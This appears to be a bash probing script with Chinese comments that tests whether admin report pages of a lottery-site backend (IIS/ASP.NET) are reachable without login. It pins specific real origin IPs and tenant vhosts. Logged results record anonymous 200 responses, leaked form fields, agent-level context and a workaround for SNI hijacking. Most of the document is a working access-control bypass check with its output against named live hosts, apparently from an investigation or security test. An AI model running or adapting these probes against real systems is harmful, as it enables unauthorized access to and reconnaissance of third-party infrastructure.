#!/usr/bin/env bash
# ============================================================
# IIS10/ASP.NET 彩票站群后台 —— /ReportNew 页面 Action 匿名可达探测
# 目标构建指纹：GET / -> 200 / 7761B / <title>管理员登录</title>
# 前置：能到源站 443；SNI 必须钉真实 vhost；零 Cookie / 零账号
# 注意：GET 与 POST 都要发 —— 405 属方法检查先于鉴权，不能当未授权证据
# ============================================================
TARGET_HOST="${TARGET_HOST:-<vhost>}"
TARGET_IP="${TARGET_IP:-<ip>}"          # A 记录会变，打前现查 DNS/DoH，勿写死
UA="Mozilla/5.0"
OUT="${OUT:-./r}"
mkdir -p "$OUT"

req () {  # req <path> [METHOD] [body] [tag]
  local path="$1" method="${2:-GET}" body="${3:-}" tag="${4:-$(echo "$path" | tr '/' '_')}"
  local args=(-sk --noproxy '*' --http1.1 --max-time 20
              --resolve "${TARGET_HOST}:443:${TARGET_IP}"
              -A "$UA" -H "Host: ${TARGET_HOST}"
              -o "${OUT}/${tag}.bin" -D "${OUT}/${tag}.hdr"
              -w '%{http_code} %{size_download}')
  if [ "$method" = "GET" ]; then
    curl "${args[@]}" "https://${TARGET_HOST}${path}"
  else
    curl "${args[@]}" -X "$method" \
         -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' \
         --data-binary "$body" "https://${TARGET_HOST}${path}"
  fi | {
    read -r code size
    local sha title loc
    sha=$(sha1sum "${OUT}/${tag}.bin" 2>/dev/null | cut -d' ' -f1 | tr 'a-f' 'A-F')
    title=$(grep -ao '<title>[^<]*' "${OUT}/${tag}.bin" 2>/dev/null | head -1 | sed 's/<title>//')
    loc=$(grep -ai '^Location:' "${OUT}/${tag}.hdr" 2>/dev/null | tr -d '\r' | head -1)
    printf '%-42s %-5s %s  %sB  %s  title=%s %s\n' "$path" "$method" "$code" "$size" "$sha" "$title" "$loc"
  }
}

echo "### 0. 构建指纹（7761B 管理员登录 = 旧族站群）"
req /
req /Member/Index

echo
echo "### 1. 缺口：/ReportNew 页面 Action，GET 与空体 POST 都要发"
req /ReportNew/Index2 GET  '' idx2_get
req /ReportNew/Index2 POST '' idx2_post
req /ReportNew/Index1 GET  '' idx1_get
req /ReportNew/Index1 POST '' idx1_post

echo
echo "### 2. 对照：同 vhost 其它 Action 仍受鉴权（302/405 即证明鉴权层存在）"
req /Member/Online         POST ''
req /ReportNew/BetZcView   GET
req /ReportNew/BetZcView   POST ''
req /IntimeSheet/Index     GET
req /Agent/AgentTopMenu    GET
req /Member/Info           GET

echo
echo "### 3. 负控：不存在的 Action（必须 404 + 0B，否则口径不可信）"
req /Home/NoSuchActionXyz  GET
req /ReportNew/NoSuchActionXyz GET

echo
echo "### 4. 命中后取页面契约（字段名 + 数据端点）"
grep -aoE 'name="[a-zA-Z]+"|id="[a-zA-Z]+"|/ReportNew/[A-Za-z0-9_]+' \
     "${OUT}/idx2_get.bin" | sort -u
grep -aoE 'var _[a-zA-Z]+ = "[^"]*"' "${OUT}/idx2_get.bin" | head -20
grep -aoE '(src|href)="/[^"]+"' "${OUT}/idx1_get.bin" | sort -u | head -20

# ------------------------------------------------------------
# 实测结果（2026-11-07 01:0x CST，task#19 / finding 1165，零 Cookie，源站 177.4.34.52）
#   GET  /                     -> 200 7761  <title>管理员登录</title>
#   GET  /ReportNew/Index2     -> 200 12579 SHA1 47ACE80772CC6789608F008CA6EA0B3886B8B833
#                                 <title>报表查询</title>
#                                 form name="queryCondiction"
#                                 LotteryType=JND282/JND28WEB、txtStartTime/txtEndTime、
#                                 reportType、SettlementStatus、
#                                 memberLoginId、memberMoney、winlostMoney
#                                 表头：查询设定/彩票类型/日期范围/报表类型/结算状态/用户名/会员余额/盈亏金额
#                                 数据端点：/ReportNew/GetLotteryInstallments
#   POST /ReportNew/Index2 ''  -> 200 12579 同一 SHA1  ⇒ 不受方法限制、无鉴权挑战
#   GET  /ReportNew/Index1     -> 200 16725 SHA1 98F90110AA268A9815553DF6B7F088D7AA09FE45
#                                 <title>Welcome</title>
#                                 引用 /default/adminscript.min.js、/default/js/home.js
#                                 链接 /Member/Index、/ReportNew/Index2
#   POST /ReportNew/Index1 ''  -> 200 16725 同一 SHA1
#   对照：
#     POST /Member/Online ''   -> 302 Location=/Member/Index?ReturnUrl=%2FMember%2FOnline
#     GET  /ReportNew/BetZcView-> 405 Allow: POST（其 POST 亦 302）
#     GET  /Home/NoSuchActionXyz -> 404 0B（负控）
#   ⇒ 鉴权层整体有效且为 Action 粒度；缺口精确落在
#     /ReportNew/Index1、/ReportNew/Index2 两条页面 Action 上。
#
# 影响边界（必读，别写过头）：
#   两页均为页面模板，正文无任何已渲染的业务数据行
#   （tr=9 / td=8 全为查询条件表）⇒ 本条只证明「后台报表功能页未鉴权可达」，
#   不等于「已读到业务数据」。数据是否泄露取决于
#   /ReportNew/GetLotteryInstallments（177.4.34.52 轮未投递，属"未测"而非"阴性"）。
# ------------------------------------------------------------
# 追加：第二源站复投（2026-11-07，task#19 / finding 1168，源站 206.119.87.20:443）
#   手法：本机 python313 自建 TLS1.2 + HTTP keep-alive 单连接，零 Cookie，
#         SNI = Host = 租户 vhost，≥1.7s/发、timeout 25s，共 43 发。
#         （python 直连不受本机 *.mm5555.co SNI 劫持影响，curl 被劫时可用此路）
#   租户 A：69820165-lys8.mm5555.co
#     GET  /ReportNew/Index2   -> 200 / 12579B / text/html / SHA1 47ACE807…（与 177.4.34.52 同）
#     POST /ReportNew/Index2   -> 200 / 12579B / 同一 SHA1（CL=0，不受方法限制）
#     GET  /ReportNew/Index1   -> 200 / 16725B / title=Welcome / iframe src=/ReportNew/Index2
#     GET  /Home/Index         -> 200 / 16311B（后台框架，iframe src=/Home/Index22）
#     GET  /Home/Index22       -> 200 / 2890B （开奖结果；该 Action 归 /Home 控制器条目）
#     页面内联脚本：_level="11"-0、__MAXLEVEL="11"-0、loginLevel="11"、maxLevel="11"、
#                   _agId=…（32位GUID，脱敏）、_urlParams="uid=&loginId="
#                   ⇒ 服务端按 11 级（最高代理级）上下文渲染匿名请求
#   租户 B：22562994-lys8.mm5555.co（同 IP 第二个真实注册租户）
#     GET  /ReportNew/Index2   -> 200 / 12579B / 同一 SHA1 47ACE807…
#     GET  /ReportNew/Index1   -> 200 / 16725B；GET /Home/Index -> 200 / 16311B
#     ⇒ 跨租户逐字节同形，属 Action 级鉴权缺失，非单租户配置
#   对照（同 vhost，全部 302 -> https://<vhost>/Member/Login?ReturnUrl=<自身路径>）：
#     GET /Agent/AgentTopMenu   GET /ReportNew/Index   GET /ResultHistory/Index
#     GET /Notices/Index        GET /AutoBuhuoSetting/Index
#     ⇒ 注意：206.119.87.20 族的登录页是 /Member/Login，不是 /Member/Index
#   负控：GET /Home/NoSuchActionXyz -> 404 / 0B
#   边界负证（关键，防写过头）：GET 与空体 POST /ReportNew/GetLotteryInstallments
#     均 -> 404 / 0B（本构建未部署取数端点）⇒ 匿名页只泄露后台功能面与表单字段契约，
#     无会员/财务数据行；不要升级为数据泄露结论。
#   台账：tasks\19\i_206a1\r.jsonl 与 body_*.bin
# ------------------------------------------------------------